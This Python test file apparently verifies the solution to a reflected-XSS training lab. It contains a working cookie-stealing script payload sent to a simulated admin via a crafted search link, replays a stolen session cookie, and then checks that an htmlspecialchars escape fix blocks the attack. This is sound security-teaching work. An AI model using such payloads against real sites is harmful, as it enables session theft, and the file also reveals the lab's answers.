"""Prove the documented solution (solution.md): the link steals the cookie of
the admin, the documented fix makes it inert, and normal use still works after
it.

Spoilers: the payloads, the cookies and the fix are exactly the ones documented
in solution.md.
"""
import unittest
import urllib.request
from urllib.parse import quote

from solution import Solution


# solution.md, "Walkthrough", a, e and f.
TAG = "<b>hi</b>"
THEFT = ("<script>document.write('<iframe src=\"log.php?c='+encodeURIComponent(document.cookie)+'\""
         " style=\"display:none\"></iframe>')</script>")
LINK = "http://localhost:9000/search.php?q=" + quote(THEFT)


class XssCookieSolution(Solution, unittest.TestCase):
    def admin_opens_the_link(self):
        """Send the link in the chat, and return the log afterwards."""
        # The reply is always the same. Only the Hints show that the browser really ran.
        text = self.shows("the page seems fine to me", "chat.php", {"link": LINK}, level=1)
        self.assertIn("JavaScript Errors in Admin", text)
        return self.page("log.php")

    def test_documented_solution(self):
        search = "search.php?q=" + quote(TAG)
        with self.subTest("the documented attack reaches its documented goal"):
            with self.subTest(task="a, the reflection"):
                self.shows(f"the search for <i>{TAG}</i>", search)
            with self.subTest(task="c, log in with a stolen cookie"):
                request = urllib.request.Request(self.base + "search.php",
                                                 headers={"Cookie": "session=0123456789abcdef"})
                with urllib.request.urlopen(request, timeout=60) as answer:
                    self.assertIn("Hello 0ldFri3nd", answer.read().decode())
            with self.subTest(task="f, steal the cookie of the admin"):
                self.assertIn("?c=session%3D1tW0rk5!4real", self.admin_opens_the_link())
        with self.subTest("the documented fix stops the same attack"):
            # solution.md, "The fix": escape on output.
            self.save_fix(self.shipped("critical.php").replace(
                '<?php echo $_GET["q"];', '<?php echo htmlspecialchars($_GET["q"]);'))
            self.until(lambda: "<i>&lt;b&gt;hi&lt;/b&gt;</i>" in self.page(search),
                       "the fix does not escape the reflection")
            self.page("log.php?action=clear")
            self.assertNotIn("?c=session%3D", self.admin_opens_the_link())
        with self.subTest("normal use still works after the fix"):
            self.shows("the search for <i>apples</i> returned no results", "search.php?q=apples")
            self.shows("Hello Alice", "search.php", {"action": "login"})
